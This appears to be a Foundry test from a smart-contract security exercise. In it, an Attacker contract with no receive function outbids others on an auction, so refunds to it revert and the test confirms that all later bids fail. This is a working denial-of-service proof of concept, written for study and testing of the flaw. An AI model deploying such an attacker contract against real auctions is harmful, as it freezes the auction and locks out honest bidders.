// SPDX-License-Identifier: MIT
pragma solidity ^0.8.34;

import {Test} from "forge-std/Test.sol";
import {Auction} from "../../src/DoS/01-Auction.sol";

contract AuctionTest is Test {
    Auction auction;
    Attacker attacker;
    address player = makeAddr("player");
    address alice = makeAddr("alice");

    receive() external payable {}   // owner (this contract) must accept its refund

    function setUp() public {
        auction = new Auction{value: 1 ether}();   // seed bid
        attacker = new Attacker(auction);
        vm.deal(player, 10 ether);
        vm.deal(alice, 10 ether);
    }

    function test_attackerFreezesAuction() public {
        vm.prank(player);
        auction.bid{value: 2 ether}();

        attacker.attack{value: 3 ether}();
        assertEq(auction.highestBidder(), address(attacker));

        vm.prank(alice);
        vm.expectRevert(Auction.FailedTransaction.selector);
        auction.bid{value: 4 ether}();

        assertEq(auction.highestBidder(), address(attacker));
    }
}

contract Attacker {
    Auction public auction;

    constructor(Auction _auction) {
        auction = _auction;
    }

    function attack() external payable {
        auction.bid{value: msg.value}();
    }
    // no receive() -> refund to this contract always reverts
}